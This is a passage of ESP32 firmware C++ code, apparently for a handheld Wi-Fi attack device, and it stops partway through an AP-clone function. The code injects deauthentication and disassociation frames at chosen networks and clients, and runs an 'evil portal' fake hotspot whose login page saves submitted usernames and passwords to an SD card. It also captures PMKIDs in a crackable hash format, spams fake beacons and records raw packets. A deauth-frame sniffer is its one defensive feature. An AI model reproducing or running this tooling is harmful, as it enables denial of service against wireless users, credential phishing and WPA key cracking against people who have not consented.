#pragma once
#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include <DNSServer.h>
#include <WebServer.h>
#include "core.h"
#include "b_gfx.h"
#include "b_sd.h"

static bool wfOk = false;
static char wfVerdict[8] = "--";
static bool wfBusy = false;

#define WF_AP_MAX 16
struct ApInfo { uint8_t bssid[6]; char ssid[33]; int ch; int rssi; };
static ApInfo s_aps[WF_AP_MAX];
static int s_apN = 0;

static bool wfReady() { return wfOk; }

static void wfInit() {
  WiFi.mode(WIFI_STA);
  // backtrace: esp_bt_controller_enable(bt.c:1725) -> coex_enable -> abort).
  if (esp_wifi_start() != ESP_OK) logf("[wf] esp_wifi_start FAIL");
  wfOk = true;
  snprintf(wfVerdict, sizeof wfVerdict, "OK");
}

static int wfScanList(bool hidden) {
  WiFi.scanDelete();
  int n = WiFi.scanNetworks(false, hidden, false, 300); // sync, 300ms/chan
  if (n < 0) {
    WiFi.scanDelete();
    n = WiFi.scanNetworks(false, hidden, false, 300);
  }
  logf("[wf] scan n=%d", n);
  s_apN = n < 0 ? 0 : (n > WF_AP_MAX ? WF_AP_MAX : n);
  for (int i = 0; i < s_apN; i++) {
    memcpy(s_aps[i].bssid, WiFi.BSSID(i), 6);
    WiFi.SSID(i).toCharArray(s_aps[i].ssid, 33);
    s_aps[i].ch = WiFi.channel(i);
    s_aps[i].rssi = WiFi.RSSI(i);
  }
  WiFi.scanDelete();
  return s_apN;
}

static void wfSelftest() {
  gfxHeader("TEST WIFI");
  uint32_t t0 = millis();
  int n = wfScanList(true);
  uint32_t ms = millis() - t0;
  gfxRow(n >= 0 && ms < 20000, "1 scan n=%d %lums", n, ms);
  for (int i = 0; i < n && i < 4; i++)
    gfxRow(true, "  %-14s c%02d %4d", s_aps[i].ssid, s_aps[i].ch, s_aps[i].rssi);
  wfOk = (n >= 0 && ms < 20000);
  snprintf(wfVerdict, sizeof wfVerdict, wfOk ? "OK" : "FAIL");
}

static bool wfStopRequested() {
  int ev = enc.poll();
  enc.ticks();
  return ev == 2;
}
static void wfBeginBusy() { wfBusy = true; enc.poll(); }
static void wfEndBusy()   { wfBusy = false; }

static int wfApListUi(const char* title, const char* hint, bool clickExit) {
  int n = s_apN, sel = 0, drawn = -1;
  for (;;) {
    if (drawn != sel) {
      gfxClearScreen();
      tft.setTextFont(1);
      tft.setTextColor(MAEL_RED);
      tft.setCursor(0, 0);
      if (n == 0) tft.printf("%s  0/0", title);
      else tft.printf("%s  %d/%d", title, sel + 1, n);
      gfxIcon(IC_WIFI, (160 - 32) / 2, 10, 2, MAEL_RED);
      if (n == 0) {
        tft.setTextColor(MAEL_INDIGO);
        tft.setCursor(0, 44);
        tft.print("no nets (scan fail?)");
      } else {
        ApInfo& a = s_aps[sel];
        tft.setTextFont(2);
        tft.setTextColor(MAEL_INDIGO2);
        char ss[21]; snprintf(ss, sizeof ss, "%s", a.ssid);  // 20 chars font2
        int w = tft.textWidth(ss);
        tft.setCursor(w > 160 ? 0 : (160 - w) / 2, 44);
        tft.print(ss);
        tft.setTextFont(1);
        tft.setTextColor(MAEL_TEXT);
        char d[40];
        snprintf(d, sizeof d, "%02X:%02X:%02X:%02X:%02X:%02X c%d %d",
                 a.bssid[0], a.bssid[1], a.bssid[2], a.bssid[3], a.bssid[4],
                 a.bssid[5], a.ch, a.rssi);
        w = tft.textWidth(d);
        tft.setCursor(w > 160 ? 0 : (160 - w) / 2, 62);
        tft.print(d);
      }
      tft.setTextFont(1);
      tft.setTextColor(MAEL_INDIGO);
      tft.setCursor(0, 72);
      tft.print(hint);
      drawn = sel;
    }
    int d = enc.ticks();
    int ev = enc.poll();
    if (n > 0 && d) sel = ((sel + d) % n + n) % n;
    if (ev == 2) return -1;
    if (ev == 1 && (clickExit || n == 0)) return -1;
    if (ev == 1 && !clickExit) return sel;
    delay(20);
  }
}

static void wfScanView() {
  gfxHeader("WIFI SCAN");
  gfxNote("scanning...");
  wfScanList(true);
  wfApListUi("AP SCAN", "turn=sel click=exit", true);
}

static uint8_t s_deauthFrame[26];
static uint16_t s_seq = 0;
// Inject one frame, return esp_err of last attempt.
static esp_err_t injectFrame(const uint8_t* f, int len) {
  uint16_t s = s_seq++;
  uint8_t b[136];
  memcpy(b, f, len);
  b[22] = (uint8_t)((s & 0x0F) << 4);
  b[23] = (uint8_t)(s >> 4);
  return esp_wifi_80211_tx(WIFI_IF_AP, b, len, true);
}
static void buildDeauthTo(const uint8_t* bssid, const uint8_t* dst) {
  memset(s_deauthFrame, 0, sizeof s_deauthFrame);
  s_deauthFrame[0] = 0xC0; s_deauthFrame[1] = 0x00;         // Deauth (Marauder default frame)
  s_deauthFrame[2] = 0x3A; s_deauthFrame[3] = 0x01;
  if (dst) memcpy(s_deauthFrame + 4, dst, 6);
  else     memset(s_deauthFrame + 4, 0xFF, 6);               // addr1 broadcast
  memcpy(s_deauthFrame + 10, bssid, 6);                      // addr2 = source AP
  memcpy(s_deauthFrame + 16, bssid, 6);                      // addr3 = bssid
  s_deauthFrame[24] = 0x02; s_deauthFrame[25] = 0x00;        // reason: leaving
}

// Kick frame: alternate deauth (0xC0) / disassoc (0xA0), reason 0x07
// (class-3 frame from nonassociated STA) - widely honored by Android STAs.
static void buildKickFrame(const uint8_t* bssid, const uint8_t* dst, bool disassoc) {
  buildDeauthTo(bssid, dst);
  s_deauthFrame[0] = disassoc ? 0xA0 : 0xC0;
  s_deauthFrame[24] = 0x07;
}
static void buildDeauth(const uint8_t* bssid) { buildDeauthTo(bssid, nullptr); }

static int s_apChCur = -1;
static void wfApOff() { WiFi.softAPdisconnect(true); s_apChCur = -1; }
static void wfApOnCh(int ch) {
  if (ch == s_apChCur) return;
  wfApOff();
  WiFi.softAP("ONI-mgmt", nullptr, ch, 0, 10);
  delay(80);
  s_apChCur = ch;
}
static void wfSpamPrintf(const char* fmt, ...) {
  va_list ap;
  va_start(ap, fmt);
  char b[48]; vsnprintf(b, sizeof b, fmt, ap); va_end(ap);
  gfxStatus("%s", b);
}

struct StaInfo { uint8_t mac[6]; int8_t rssi; uint32_t seen; };
static StaInfo s_stas[16];
static int s_staN = 0;
static uint8_t s_staTarget[6];
static volatile uint32_t s_rxData = 0, s_rxMgmt = 0;

static void IRAM_ATTR staRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  if (p->rx_ctrl.sig_len < 26) return;
  if (memcmp(f + 4, s_staTarget, 6) != 0) return;   // A1 == BSSID -> uplink
  if (type == WIFI_PKT_MGMT) s_rxMgmt++; else s_rxData++;
  int i = 0;   // client MAC = A2 (f+10), same for data and uplink mgmt
  for (; i < s_staN; i++) if (memcmp(s_stas[i].mac, f + 10, 6) == 0) break;
  if (i == s_staN) {
    if (s_staN >= 16) return;
    memcpy(s_stas[i].mac, f + 10, 6);
    s_staN++;
  }
  s_stas[i].rssi = p->rx_ctrl.rssi;
  s_stas[i].seen = millis();
}

static int wfStaListUi(const char* title, const char* hint, bool clickExit) {
  int sel = 0, drawn = -1;
  for (;;) {
    if (drawn != sel) {
      gfxClearScreen();
      tft.setTextFont(1);
      tft.setTextColor(MAEL_RED);
      tft.setCursor(0, 0);
      if (s_staN == 0) tft.printf("%s  0/0", title);
      else tft.printf("%s  %d/%d", title, sel + 1, s_staN);
      gfxIcon(IC_TARGETSTA, (160 - 32) / 2, 10, 2, MAEL_RED);
      if (s_staN == 0) {
        tft.setTextColor(MAEL_INDIGO);
        tft.setCursor(0, 44);
        tft.print("no stations");
      } else {
        StaInfo& st = s_stas[sel];
        tft.setTextFont(2);
        tft.setTextColor(MAEL_INDIGO2);
        char m[20];
        snprintf(m, sizeof m, "%02X:%02X:%02X:%02X:%02X:%02X",
                 st.mac[0], st.mac[1], st.mac[2], st.mac[3], st.mac[4], st.mac[5]);
        tft.setCursor((160 - tft.textWidth(m)) / 2, 44);
        tft.print(m);
        tft.setTextFont(1);
        tft.setTextColor(MAEL_TEXT);
        tft.setCursor((160 - tft.textWidth("rssi")) / 2, 62);
        tft.printf("rssi %d", st.rssi);
      }
      tft.setTextFont(1);
      tft.setTextColor(MAEL_INDIGO);
      tft.setCursor(0, 72);
      tft.print(hint);
      drawn = sel;
    }
    int d = enc.ticks();
    int ev = enc.poll();
    if (s_staN > 0 && d) sel = ((sel + d) % s_staN + s_staN) % s_staN;
    if (ev == 2) return -1;
    if (ev == 1 && (clickExit || s_staN == 0)) return -1;
    if (ev == 1) return sel;
    delay(20);
  }
}

static void wfStaCollect(int sec) {
  esp_wifi_set_promiscuous_rx_cb(staRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint32_t t0 = millis();
  while (wfBusy && !wfStopRequested() && millis() - t0 < (uint32_t)sec * 1000) {
    wfSpamPrintf("sta=%d long=stop", s_staN);
    delay(20);
  }
  esp_wifi_set_promiscuous(false);
  wfEndBusy();
}

static void wfDeauthTarget() {
  gfxHeader("DEAUTH TARGET");
  gfxNote("scan...");
  wfScanList(true);
  int idx = wfApListUi("DEAUTH TARGET", "turn=sel click=run long=back", false);
  if (idx < 0) return;
  ApInfo& a = s_aps[idx];
  logf("[deauth] target '%s' ch%d rssi%d", a.ssid, a.ch, a.rssi);
  // learn this AP's clients (station must be active: ping/traffic)
  memcpy(s_staTarget, a.bssid, 6);
  s_staN = 0;
  gfxHeader("DEAUTH TARGET");
  gfxRow(true, "%-15s c%02d", a.ssid, a.ch);
  gfxNote("collect...");
  wfApOnCh(a.ch);
  esp_wifi_set_channel(a.ch, WIFI_SECOND_CHAN_NONE);
  wfStaCollect(12);
  int ncl = s_staN;
  logf("[deauth] target '%s' clients=%d", a.ssid, ncl);
  esp_wifi_set_max_tx_power(84);       // 20 dBm cap
  wfBeginBusy();
  long sent = 0;
  uint32_t it = 0, statAt = millis();
  while (wfBusy && !wfStopRequested()) {
    if (ncl > 0) buildKickFrame(a.bssid, s_stas[it % ncl].mac, it & 1);
    else         buildKickFrame(a.bssid, nullptr, it & 1);   // fallback: broadcast
    if (injectFrame(s_deauthFrame, 26) == ESP_OK) sent++;
    if (millis() - statAt >= 500) {
      wfSpamPrintf("sent=%ld", sent);
      statAt = millis();
    }
    if (++it % 64 == 0) delay(1);  // yield for idle task (task WDT), keeps ~full rate
  }
  wfApOff();
  wfEndBusy();
  logf("[deauth] target '%s' stopped sent=%ld", a.ssid, sent);
}

// ---------- 4. Evil portal (AP + captive redirect) ----------
static DNSServer s_dns;
static WebServer* s_web = nullptr;
static const char* PORTAL_SSID = "Free Wi-Fi ONI";
static const char* REDIRECT_URL = "http://192.168.4.1/portal";

static void wfPortalPage() {
  String h = "<!DOCTYPE html><html><head><meta charset=utf-8>"
             "<meta name=viewport content='width=device-width,initial-scale=1'>"
             "<title>Wi-Fi login</title></head><body style='font-family:sans-serif;padding:16px'>"
             "<h3>Network activation</h3>"
             "<form method=post action=/login>"
             "<input name=user placeholder='user' style='width:100%;padding:8px'><br><br>"
             "<input name=pass type=password placeholder='code' style='width:100%;padding:8px'><br><br>"
             "<button style='padding:8px 24px'>Connect</button></form></body></html>";
  s_web->send(200, "text/html; charset=utf-8", h);
}

static void wfPortalHandler() {
  s_web->sendHeader("Location", REDIRECT_URL, true);
  s_web->send(302, "text/plain", "redirect");
}

static void wfEvilPortal() {
  gfxHeader("WIFI EVIL PORTAL");
  WiFi.scanDelete();
  WiFi.softAP(PORTAL_SSID);
  delay(200);
  IPAddress ip = WiFi.softAPIP();
  s_dns.start(53, "*", ip);
  if (s_web) { s_web->close(); delete s_web; }
  s_web = new WebServer(80);
  s_web->on("/generate_204", wfPortalHandler);   // Android
  s_web->on("/hotspot-detect.html", wfPortalHandler); // iOS
  s_web->on("/library.js", wfPortalHandler);     // iOS captive check
  s_web->on("/portal", wfPortalPage);
  s_web->on("/login", HTTP_POST, []() {
    String u = s_web->arg("user"), p = s_web->arg("pass");
    logf("[portal] login user='%s' pass='%s'", u.c_str(), p.c_str());
    if (sdBeginWork()) {
      File f = SD.open("/logs/portal.log", FILE_APPEND);
      if (f) { f.printf("%lu user=%s pass=%s\n", millis(), u.c_str(), p.c_str()); f.close(); }
      sdEndWork();
    }
    s_web->sendHeader("Location", REDIRECT_URL, true);
    s_web->send(302, "text/plain", "ok");
  });
  s_web->onNotFound(wfPortalHandler);
  s_web->begin();
  gfxRow(true, "AP '%s'", PORTAL_SSID);
  gfxRow(true, "ip=%s dns->portal", ip.toString().c_str());
  gfxNote("key = stop");
  wfBeginBusy();
  int cli = 0;
  while (wfBusy && !wfStopRequested()) {
    s_dns.processNextRequest();
    s_web->handleClient();
    int c = WiFi.softAPgetStationNum();
    if (c > cli) logf("[portal] client connected n=%d", c);
    cli = c;
    wfSpamPrintf("clients=%d heap=%u", cli, ESP.getFreeHeap());
    delay(5);
  }
  s_web->close();
  delete s_web;
  s_web = nullptr;
  s_dns.stop();
  wfApOff();
  wfEndBusy();
  gfxNote("STOP: portal off");
}

#define HS_Q_LEN 32
#define HS_MAXLEN 160
struct HsPkt { uint16_t len; uint32_t ms; uint8_t bssid[6]; uint8_t data[HS_MAXLEN]; };
static volatile HsPkt s_hsQ[HS_Q_LEN];
static volatile uint8_t s_hsW = 0, s_hsR = 0;

static void hsWritePcapHeader(File& f) {
  uint8_t gh[24] = { 0xd4,0xc3,0xb2,0xa1, 2,0,4,0, 0,0,0,0, 0,0,0,0, 0xff,0xff,0xff,0xff, 105,0,0,0 };
  f.write(gh, 24);
}
static void hsWritePcapRec(File& f, uint32_t ms, const uint8_t* d, uint16_t n) {
  uint8_t rh[16];
  uint32_t sec = ms / 1000, usec = (ms % 1000) * 1000;
  uint32_t n32 = n;
  memcpy(rh, &sec, 4); memcpy(rh + 4, &usec, 4);
  memcpy(rh + 8, &n32, 4); memcpy(rh + 12, &n32, 4);
  f.write(rh, 16);
  f.write(d, n);
}

#define SNIF_Q_LEN 24
#define SNIF_MAXLEN 256
struct SnifPkt { uint16_t len; uint32_t ms; uint8_t ch; int8_t rssi; uint8_t data[SNIF_MAXLEN]; };
static volatile SnifPkt s_snQ[SNIF_Q_LEN];
static volatile uint8_t s_snW = 0, s_snR = 0;
static volatile uint8_t s_snMask[32];
static void snifMask(int cnt, ...) {
  memset((void*)s_snMask, cnt ? 0 : 0xFF, 32);
  va_list ap; va_start(ap, cnt);
  for (int i = 0; i < cnt; i++) { uint8_t b = va_arg(ap, int); s_snMask[b >> 3] |= 1 << (b & 7); }
  va_end(ap);
}
static volatile uint32_t s_snPkts = 0;

static void IRAM_ATTR snifRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  int len = p->rx_ctrl.sig_len;
  if (len < 4) return;
  uint8_t fc = p->payload[0];
  if (!(s_snMask[fc >> 3] & (1 << (fc & 7)))) return;
  uint8_t w = (s_snW + 1) % SNIF_Q_LEN;
  if (w == s_snR) return;
  uint16_t n = len > SNIF_MAXLEN ? SNIF_MAXLEN : len;
  memcpy((void*)s_snQ[s_snW].data, p->payload, n);
  s_snQ[s_snW].len = n;
  s_snQ[s_snW].ms = millis();
  s_snQ[s_snW].ch = p->rx_ctrl.channel;
  s_snQ[s_snW].rssi = p->rx_ctrl.rssi;
  s_snPkts++;
  s_snW = w;
}

static void snifRun(const char* title, uint32_t hopMs,
                    void (*onPkt)(const SnifPkt&), const char* sdPath) {
  gfxHeader(title);
  File rf;
  if (sdPath) {
    if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
    rf = SD.open(sdPath, FILE_APPEND);
    if (!rf) { sdEndWork(); gfxNote("open FAIL"); return; }
    if (rf.size() == 0) hsWritePcapHeader(rf);
  }
  gfxRowAt(58, MAEL_INDIGO, "start...");
  tft.setTextFont(1);
  tft.setTextColor(MAEL_INDIGO);
  tft.setCursor(0, 72);
  tft.print("hop ch1-13 long=stop");
  s_snW = s_snR = 0; s_snPkts = 0;
  esp_wifi_set_promiscuous_rx_cb(snifRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint8_t ch = 1;
  uint32_t chAt = 0, rateAt = 0, flushAt = 0;
  uint32_t ratePkts = 0;
  uint32_t shown = 0xFFFFFFFF;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= hopMs) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_snR != s_snW) {
      SnifPkt pk;
      memcpy(&pk, (const void*)&s_snQ[s_snR], sizeof pk);
      s_snR = (s_snR + 1) % SNIF_Q_LEN;
      if (onPkt) onPkt(pk);
      if (rf) { hsWritePcapRec(rf, pk.ms, pk.data, pk.len); }
    }
    if (rf && millis() - flushAt >= 250) { rf.flush(); flushAt = millis(); }
    if (millis() - rateAt >= 1000) {
      ratePkts = s_snPkts - ratePkts;
      rateAt = millis();
      if (s_snPkts != shown) { gfxBig(24, 2, MAEL_INDIGO2, "%lu", s_snPkts); shown = s_snPkts; }
      gfxRowAt(58, MAEL_INDIGO, "%u p/s  ch%02d%s", ratePkts, ch, rf ? "  ->SD" : "");
    }
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  if (rf) { rf.close(); sdEndWork(); }
  wfEndBusy();
  logf("[snif] %s pkts=%lu", title, s_snPkts);
}
#define DA_MAX 12
struct DaPair { uint8_t sa[6], da[6]; uint32_t n, t0, tLast; };
static DaPair s_daTab[DA_MAX];
static int s_daN = 0;

static void deauthCb(const SnifPkt& pk) {
  if (pk.len < 26) return;
  const uint8_t* sa = pk.data + 10;
  const uint8_t* da = pk.data + 4;
  int i = 0;
  for (; i < s_daN; i++)
    if (memcmp(s_daTab[i].sa, sa, 6) == 0 && memcmp(s_daTab[i].da, da, 6) == 0) break;
  if (i == s_daN) {
    if (s_daN >= DA_MAX) return;
    memcpy(s_daTab[i].sa, sa, 6);
    memcpy(s_daTab[i].da, da, 6);
    s_daTab[i].n = 0;
    s_daTab[i].t0 = pk.ms;
    s_daN++;
  }
  s_daTab[i].n++;
  s_daTab[i].tLast = pk.ms;
  logf("[deauth!] %02X:%02X:%02X:%02X:%02X:%02X -> %02X:%02X:%02X rssi=%d",
       sa[0], sa[1], sa[2], sa[3], sa[4], sa[5], da[0], da[1], da[2], pk.rssi);
}

static void daLogWrite() {
  if (s_daN == 0 || !sdBeginWork()) return;
  File f = SD.open("/logs/deauth.log", FILE_APPEND);
  if (f) {
    for (int i = 0; i < s_daN; i++) {
      char ln[96];
      int o = snprintf(ln, sizeof ln, "%lu:", (unsigned long)s_daTab[i].t0);
      for (int k = 0; k < 6; k++) o += snprintf(ln + o, sizeof ln - o, "%02X", s_daTab[i].sa[k]);
      ln[o++] = '>';
      for (int k = 0; k < 6; k++) o += snprintf(ln + o, sizeof ln - o, "%02X", s_daTab[i].da[k]);
      o += snprintf(ln + o, sizeof ln - o, " x%lu\n", (unsigned long)s_daTab[i].n);
      f.write((const uint8_t*)ln, o);
    }
    f.close();
  }
  sdEndWork();
}

#define BEACON_MAX 128
static void wfDeauthSniff() {
  s_daN = 0;
  snifMask(2, 0xC0, 0xA0);
  snifRun("DEAUTH SNIFF", 150, deauthCb, nullptr);
  daLogWrite();
  char b[40]; snprintf(b, sizeof b, "pairs=%d  /logs/deauth.log", s_daN);
  gfxNote(b);
}

static void wfRawCapture() {
  char path[64];
  int i = 0;
  if (sdBeginWork()) {
    while (i < 999) { snprintf(path, sizeof path, "/wifi/captures/raw_%03d.pcap", i);
      if (!SD.exists(path)) break; i++; }
    sdEndWork();
  } else { gfxHeader("RAW CAPTURE"); gfxNote("SD mount FAIL"); return; }
  snifMask(0); snifRun("RAW CAPTURE", 60, nullptr, path);
}

static void wfDeauthTargetSta() {
  gfxHeader("DEAUTH STA");
  gfxNote("scan...");
  wfScanList(true);
  int ai = wfApListUi("DEAUTH STA: AP", "turn=sel click=run long=back", false);
  if (ai < 0) return;
  ApInfo& a = s_aps[ai];
  memcpy(s_staTarget, a.bssid, 6);
  s_staN = 0;
  gfxHeader("DEAUTH STA: COLLECT");
  gfxRow(true, "%-15s c%02d", a.ssid, a.ch);
  gfxNote("listen 10s for stations");
  wfApOnCh(a.ch);
  esp_wifi_set_channel(a.ch, WIFI_SECOND_CHAN_NONE);
  wfStaCollect(10);
  int si = wfStaListUi("DEAUTH STA: PICK", "turn=sel click=run long=back", false);
  if (si < 0) { wfApOff(); return; }
  gfxHeader("DEAUTH STA: RUN");
  gfxRow(true, "to %02X:%02X:%02X:%02X:%02X:%02X", s_stas[si].mac[0], s_stas[si].mac[1],
         s_stas[si].mac[2], s_stas[si].mac[3], s_stas[si].mac[4], s_stas[si].mac[5]);
  gfxNote("long=stop");
  wfApOnCh(a.ch);
  wfBeginBusy();
  long sent = 0;
  uint32_t it = 0;
  while (wfBusy && !wfStopRequested()) {
    buildKickFrame(a.bssid, s_stas[si].mac, it & 1);
    if (injectFrame(s_deauthFrame, 26) == ESP_OK) sent++;
    if (++it % 64 == 0) delay(1);  // yield for idle task (task WDT)
  }
  wfApOff();
  wfEndBusy();
  logf("[deauth-sta] ap='%s' sent=%ld", a.ssid, sent);
}

// SSID*:<BSSID>:<STA>:<PMKID> (hex uppercase). STA = addr1 msg1: PMKID
#define PMK_MAX 8
static uint8_t s_pmkSeen[PMK_MAX][12];
static int s_pmkN = 0;

static void IRAM_ATTR pmkidRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 26) return;
  uint8_t fc = f[0];
  int hlen = ((fc & 0x80) ? 26 : 24);          // +QoS
  if (len < hlen + 14 + 4) return;
  if (!(f[hlen + 6] == 0x88 && f[hlen + 7] == 0x8E)) return;
  int found = -1;
  for (int i = hlen + 12; i + 6 <= len; i++)
    if (f[i] == 0xDD && f[i + 1] == 0x14 && f[i + 2] == 0x00 &&
        f[i + 3] == 0x0F && f[i + 4] == 0xAC && f[i + 5] == 0x04) { found = i; break; }
  if (found < 0) return;
  if (len < found + 6 + 16) return;
  uint8_t w = (s_hsW + 1) % HS_Q_LEN;
  if (w == s_hsR) return;
  uint16_t n = len > HS_MAXLEN ? HS_MAXLEN : len;
  memcpy((void*)s_hsQ[s_hsW].data, f, n);
  memcpy((void*)s_hsQ[s_hsW].bssid, f + 10, 6); // addr2 = AP (FromDS: M1)
  s_hsQ[s_hsW].len = n;
  s_hsQ[s_hsW].ms = millis();
  s_hsW = w;
}

static void pmkidEscSsid(const char* in, char* out, int outn) {
  int o = 0;
  for (const char* c = in; *c && o < outn - 6; c++) {
    unsigned char ch = (unsigned char)*c;
    if (ch == ':' || ch == '*' || ch == '\\')
      o += snprintf(out + o, outn - o, "\\%c", ch);
    else if (ch >= 0x20 && ch < 0x7F)
      out[o++] = (char)ch;
    else
      o += snprintf(out + o, outn - o, "\\x%02X", ch);
  }
  out[o] = 0;
}

static void wfPmkidSniff() {
  gfxHeader("PMKID SNIFF");
  gfxNote("pre-scan (ssid names)...");
  int cached = wfScanList(true);
  if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
  File f = SD.open("/handshakes/pmkid.22000", FILE_APPEND);
  if (!f) { sdEndWork(); gfxNote("open FAIL"); return; }
  gfxRow(cached > 0, "nets cached=%d", cached);
  gfxNote("promisc ch1-13 long=stop");
  s_hsW = s_hsR = 0; s_pmkN = 0;
  memset(s_pmkSeen, 0, sizeof s_pmkSeen);
  esp_wifi_set_promiscuous_rx_cb(pmkidRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  long total = 0, saved = 0;
  uint8_t ch = 1;
  uint32_t chAt = 0;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= 300) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_hsR != s_hsW) {
      HsPkt pk;
      memcpy(&pk, (const void*)&s_hsQ[s_hsR], sizeof pk);
      s_hsR = (s_hsR + 1) % HS_Q_LEN;
      int pos = -1;
      for (int i = 14; i + 6 <= pk.len; i++)
        if (pk.data[i] == 0xDD && pk.data[i + 1] == 0x14 && pk.data[i + 2] == 0x00 &&
            pk.data[i + 3] == 0x0F && pk.data[i + 4] == 0xAC && pk.data[i + 5] == 0x04) { pos = i; break; }
      if (pos < 0 || pk.len < pos + 22) { total++; continue; }
      const uint8_t* bssid = pk.data + 10;  // addr2 = AP
      const uint8_t* sta   = pk.data + 4;
      static const uint8_t bcast[6] = { 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF };
      if (memcmp(sta, bcast, 6) == 0) { total++; continue; }
      bool dup = false;
      for (int i = 0; i < s_pmkN; i++)
        if (memcmp(s_pmkSeen[i], bssid, 6) == 0 &&
            memcmp(s_pmkSeen[i] + 6, sta, 6) == 0) { dup = true; break; }
      if (dup) { total++; continue; }
      if (s_pmkN >= PMK_MAX) { total++; continue; }
      memcpy(s_pmkSeen[s_pmkN], bssid, 6);
      memcpy(s_pmkSeen[s_pmkN] + 6, sta, 6);
      s_pmkN++;
      char ssid[64]; strcpy(ssid, "?");
      for (int a = 0; a < s_apN; a++)
        if (memcmp(s_aps[a].bssid, bssid, 6) == 0) { strcpy(ssid, s_aps[a].ssid); break; }
      char esc[128]; pmkidEscSsid(ssid, esc, sizeof esc);
      char line[256];
      snprintf(line, sizeof line, "%s*:", esc);
      int o = strlen(line);
      for (int k = 0; k < 6; k++) o += snprintf(line + o, sizeof line - o, "%02X", bssid[k]);
      line[o++] = ':';
      for (int k = 0; k < 6; k++) o += snprintf(line + o, sizeof line - o, "%02X", sta[k]);
      line[o++] = ':';
      const uint8_t* pm = pk.data + pos + 6;
      for (int k = 0; k < 16; k++) o += snprintf(line + o, sizeof line - o, "%02X", pm[k]);
      line[o++] = '\n';
      f.write((const uint8_t*)line, o);
      f.flush();
      saved++;
      logf("[pmkid] %s", line);
      total++;
    }
    wfSpamPrintf("pmkid=%ld pk=%ld ch%d", saved, total, ch);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  f.close();
  s_pmkN = 0; s_hsW = s_hsR = 0;
  sdEndWork();
  wfEndBusy();
  gfxNote("STOP: /handshakes/pmkid.22000");
  logf("[pmkid] stopped saved=%ld pk=%ld", saved, total);
}

static uint8_t s_beacon[BEACON_MAX];
static int s_beaconLen = 0;

static void buildBeacon(const char* ssid, const uint8_t* bssid, bool wpa) {
  memset(s_beacon, 0, sizeof s_beacon);
  s_beacon[0] = 0x80; s_beacon[1] = 0x00;              // Beacon
  memset(s_beacon + 4, 0xFF, 6);                        // addr1 broadcast
  memcpy(s_beacon + 10, bssid, 6);                      // addr2 src = BSSID
  memcpy(s_beacon + 16, bssid, 6);                      // addr3 = BSSID
  uint32_t us = micros();
  memcpy(s_beacon + 24, &us, 4);
  s_beacon[28] = (uint8_t)(millis() / 1000);
  s_beacon[32] = 0x64; s_beacon[33] = 0x00;             // interval 100 TU
  s_beacon[34] = 0x11; s_beacon[35] = 0x04;             // caps: ESS+short slot+RSN
  int i = 36;
  uint8_t sl = (uint8_t)strlen(ssid); if (sl > 32) sl = 32;
  s_beacon[i++] = 0x00; s_beacon[i++] = sl;
  memcpy(s_beacon + i, ssid, sl); i += sl;
  s_beacon[i++] = 0x01; s_beacon[i++] = 8;              // supported rates
  static const uint8_t rates[8] = { 0x82,0x84,0x8b,0x96,0x0c,0x12,0x18,0x24 };
  memcpy(s_beacon + i, rates, 8); i += 8;
  if (wpa) {
    static const uint8_t rsn[22] = { 0x30,20, 0x01,0x00,
      0x00,0x0F,0xAC,0x04, 0x01,0x00, 0x00,0x0F,0xAC,0x04,
      0x01,0x00, 0x00,0x0F,0xAC,0x02, 0x00,0x00 };
    memcpy(s_beacon + i, rsn, 22); i += 22;
  }
  s_beaconLen = i;
}

static const char* const SPAM_SSIDS[] = {
  "Free Wi-Fi", "PrettyFBI Van 12", "iPhone 15", "TP-Link_5G", "Xfinity WiFi",
  "FBI Surveillance Van", "Starlink", "Guest Network", "SpamBeacon", "TellMyWiFiLoveMe",
};

static void wfBeaconSpamRandom() {
  gfxHeader("BEACON RANDOM");
  if (!wfOk) { gfxNote("wifi fail"); return; }
  int sn = (int)(sizeof(SPAM_SSIDS) / sizeof(SPAM_SSIDS[0]));
  gfxNote("long=stop");
  wfBeginBusy();
  long sent = 0;
  int i = 0;
  uint8_t bssid[6];
  while (wfBusy && !wfStopRequested()) {
    const char* ssid = SPAM_SSIDS[i % sn];
    int ch = i % 13 + 1;
    for (int k = 0; k < 6; k++) bssid[k] = (uint8_t)((i * 53 + k * 197 + 13) & 0xFE);
    bssid[0] |= 0x02;  // locally administered, unicast
    wfApOnCh(ch);
    buildBeacon(ssid, bssid, true);
    for (int k = 0; k < 8 && wfBusy && !wfStopRequested(); k++) {
      if (injectFrame(s_beacon, s_beaconLen)) sent++;
      delay(2);
    }
    wfSpamPrintf("#%d '%.10s' c%d s=%ld", i, ssid, ch, sent);
    i++;
  }
  wfApOff();
  wfEndBusy();
  logf("[beacon] sent=%ld", sent);
}

static void wfApClone() {
  gfxHeader("AP CLONE");
  gfxNote("scan...");
  wfScanList(true);
  int idx = wfApListUi("AP CLONE", "turn=sel click=run long=back", false);
  if (idx < 0) return;
  ApInfo& a = s_aps[idx];
  gfxHeader("AP CLONE");
  gfxRow(true, "%-15s c%02d", a.ssid, a.ch);
  gfxNote("long=stop");
